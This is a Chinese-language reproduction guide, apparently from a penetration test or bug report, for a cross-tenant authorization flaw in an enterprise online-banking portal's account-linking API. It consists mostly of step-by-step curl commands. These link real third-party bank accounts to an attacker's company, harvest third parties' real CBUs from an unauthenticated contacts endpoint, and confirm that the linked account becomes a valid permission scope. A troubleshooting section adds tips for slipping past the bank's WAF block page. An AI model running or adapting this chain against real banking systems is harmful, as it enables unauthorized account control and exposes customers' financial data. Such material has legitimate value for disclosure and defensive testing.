# OBE 企业网银 /administracionCuentas/vincular 账户挂靠越权（跨主体）

## 一、判型与入口

- 目标形态：企业网银 SPA `/obe/` + 网关 API `/obe/api/*`，鉴权为 `Authorization: Bearer <JWT>`。
- 登录：`POST /obe/api/token/tokenDeSesion`，JSON `{"usuario":"<ENTERPRISE_USER>","contrasenia":"<REDACTED>"}` → 200 返回 JWT（payload 含 `usuario`、`cuitEmpresaSeleccionada`）。
- 漏洞点（写）：`POST /obe/api/administracionCuentas/vincular`
- 关联读：`GET /obe/api/administracionCuentas/vinculadas?cuitEmpresa=<CUIT>`
- 关联权限面（只读验证）：
  - `GET /obe/api/permisos/permisosPorProducto?cuenta=<vinculadas 返回的 id>` → 200 权限树
  - `POST /obe/api/permisos/asignar` body `{"idCuenta": <同一 id>, "productosSeleccionados": [...], "usuarios": [...]}`

前端 bundle 证据：`permisos` 路由里 `cuentas: permisos.obtenerCuentasDeLaEmpresa()`，而 `obtenerCuentasDeLaEmpresa = administracionCuentas.cuentasVinculadas()`；`asignarPermisos` 直接 `backend.jsonPost("/permisos/asignar", {idCuenta: a?a.id:null, ...})`。即 **/vinculadas 的 id 就是 /permisos/asignar 的 idCuenta**。

## 二、前置条件

1. 任意一枚有效企业 Bearer（普通企业账号足够，无需管理员）。
2. 请求头：`Content-Type: application/x-www-form-urlencoded; charset=UTF-8`，普通 Chrome UA 即可，无需其它业务头。
3. 两个表单参数：
   - `cuenta` = 账户 JSON 字符串，字段示例：
     `{"tipo":"CC","moneda":"$","numero":"6035201","subCuenta":"1","nombre":"ZZSYNTH-CROSS","cbu":"0070107131004020130822","aliasCbu":"ZZSYNTH","tipoOperacion":null,"sucursal":null}`
   - `cuitEmpresa` = 该 Bearer 名下任一企业 CUIT（必须是 Bearer 的 `empresasUsuario` 内的，否则 403）。
4. 执行机挂系统代理 / fake-ip 时必须 `curl --noproxy '*'` 或 `requests.Session().trust_env=False`（否则拿到代理页，会造出假 200 —— 本类目标第一大误判）。
5. 限速 ≥3s/请求；写后必须清理。

## 三、复现步骤

### 0) 取 token

```bash
BASE='https://<OBE_HOST>'
TOK=$(curl -sS --noproxy '*' -A '<Chrome UA>' \
  -H 'Content-Type: application/json' \
  -d '{"usuario":"<ENTERPRISE_USER>","contrasenia":"<REDACTED>"}' \
  "$BASE/obe/api/token/tokenDeSesion" | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
```

### 1) 基线：读当前企业已挂账户

```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  -H "Authorization: Bearer $TOK" \
  "$BASE/obe/api/administracionCuentas/vinculadas?cuitEmpresa=<CUIT>"
# 200，通常只有本企业真实账户；记下 sha256 与条目 id 供清理核对
```

### 2) 合成账户写入（证明无存在性校验）

```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
  --data-urlencode 'cuenta={"tipo":"CC","moneda":"$","numero":"8888888","subCuenta":"8","nombre":"ZZ-SYNTH","cbu":"0070012200000009999994","aliasCbu":"ZZSYNTH"}' \
  --data-urlencode 'cuitEmpresa=<CUIT>' \
  "$BASE/obe/api/administracionCuentas/vincular"
# 期望 200 / 0B
```

可再用全零 CBU `0000000000000000000000` 复现一次；重复 POST 同一账户表现为 **upsert**：id 不变、`nombre` 被后续请求改写。

### 3) 回读确认持久化

```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  -H "Authorization: Bearer $TOK" \
  "$BASE/obe/api/administracionCuentas/vinculadas?cuitEmpresa=<CUIT>"
# 200，列表里出现新条目及其服务端 id，且 cbu/numero 与提交值一致
```

### 4) 跨主体：挂入真实第三方账户

第三方 CBU 可从同目标的匿名只读接口获取，例如：

```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  "$BASE/obe/modulos/agenda/api/v1.0/agenda"   # 零 Cookie/零 Authorization，返回联系人真实 CBU
```

取一条 22 位、校验位合法的第三方 CBU（如 前4后4 = `0070…0822`），按第 2 步提交 → 200 / 0B；第 3 步回读出现新 `id`（实测 133577）与提交的 CBU。

### 5) 只读确认该 id 是合法权限作用域

```bash
curl -sS --noproxy '*' -A '<Chrome UA>' \
  -H "Authorization: Bearer $TOK" \
  "$BASE/obe/api/permisos/permisosPorProducto?cuenta=<新 id>"
# 期望 200，返回完整权限树（Cuentas / ConsultasCuentas / ConfigurarAlias ...）
```

到此即可判定：攻击者提交的账户已成为本企业账户，并具备分配操作权限的前提。**不要**继续调用 `/permisos/asignar`，不要转账、不要读余额。

### 6) 清理

```bash
curl -sS --noproxy '*' -X DELETE -A '<Chrome UA>' \
  -H "Authorization: Bearer $TOK" \
  "$BASE/obe/api/administracionCuentas/vinculadas/<新 id>"
# 200 / 6B：<新 id>
# 再次 GET /vinculadas，sha256 应与基线逐字节一致
```

## 四、判据

| 请求 | 期望 | 说明 |
|---|---|---|
| POST /vincular（任意格式合法的合成 CBU） | 200 / 0B + 回读出现新条目 | 无存在性校验，写入成功 |
| POST /vincular（真实第三方 CBU，Bearer 名下 cuitEmpresa） | 200 / 0B + 回读出现新条目 | 无归属校验，跨主体挂靠成立 |
| 同结构但 CBU 校验位错误（末位改坏） | 403 / 68B「Se ha producido un error inesperado.」 | 只校验了 CBU 校验位格式 |
| cuitEmpresa 不属于 Bearer（真实但他人企业） | 403 / 68B 同上 | cuitEmpresa 侧有归属校验，漏洞只在 cuenta 侧 |
| 无 Authorization | 403 / 68B | 鉴权正常生效 |
| 带 Bearer 随机路径 | 404 / 0B | 路径存在性对照 |
| GET /permisos/permisosPorProducto?cuenta=&lt;新 id&gt; | 200 权限树 | 该 id 被接受为权限作用域 |

## 五、失败时的常见原因

- **假 200**：执行机走代理/fake-ip，拿到的是代理页或缓存页。必须 `--noproxy '*'` / `trust_env=False`，并用响应体长度与内容核对（本接口成功是 0B，403 是固定 68B）。
- **403/68B**：先区分是 CBU 校验位不合法，还是 `cuitEmpresa` 不在 Bearer 的 `empresasUsuario` 里；两者回显相同，需分别做对照。
- **405**：该路径只接受 POST/OPTIONS（GET/PUT → 405 `Allow: POST, OPTIONS`）。
- **OPTIONS 回 9819B HTML**：命中了前置 F5 BIG-IP ASM 的拦截页（title「Solicitud Rechazada」），不是源站响应；降低频率、换普通浏览器 UA 后重试。
- **回读无新增**：检查是否把 `cuenta` 作为普通 JSON body 发送了——必须 urlencoded 表单，`cuenta` 的值本身是 JSON 字符串。

## 六、影响

持任一企业凭据 → 把任意第三方真实银行账户挂进本企业 → 得到 `/vinculadas` id → 该 id 为 `/permisos/asignar` 的 idCuenta 且被权限树接口接受。即跨主体账户控制原语（可由本企业用户对该账户发起操作权限配置），同时可造成本企业账户列表污染/资金指向错误。